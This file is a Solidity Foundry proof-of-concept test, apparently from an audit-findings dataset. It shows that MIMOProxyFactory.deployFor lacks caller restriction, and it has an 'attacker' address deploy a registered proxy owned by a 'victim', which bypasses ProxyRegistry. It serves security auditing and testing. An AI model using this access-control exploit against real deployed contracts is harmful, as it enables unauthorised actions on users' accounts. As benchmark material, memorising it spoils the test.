// SPDX-License-Identifier: MIT
// sample_id: ac_code4rena/2022-08-mimo__M6
// Bug: MIMOProxyFactory.deployFor(address owner) is public with no caller restriction, allowing anyone to deploy MIMOProxy instances for any owner directly, bypassing ProxyRegistry.
// Test: An unauthorized caller invokes deployFor(victim) directly on MIMOProxyFactory and deploys a registered proxy owned by victim.

pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../../contracts/code4rena/2022-08-mimo/M6_MIMOAutoAction/MIMOProxyFactory.sol";

contract MIMOAutoAction_poc is Test {
    MIMOProxy public base;
    MIMOProxyFactory public factory;

    address public attacker = address(0xBEEF);
    address public victim = address(0xCAFE);

    function setUp() public {
        base = new MIMOProxy();
        factory = new MIMOProxyFactory(address(base));
    }

    function test_deployFor_bypassRegistry() public {
        vm.prank(attacker);
        IMIMOProxy proxy = factory.deployFor(victim);

        assertTrue(address(proxy) != address(0), "proxy not deployed");
        assertTrue(factory.isProxy(address(proxy)), "proxy not marked in factory");
        assertEq(proxy.owner(), victim, "proxy owner should be victim");
    }
}
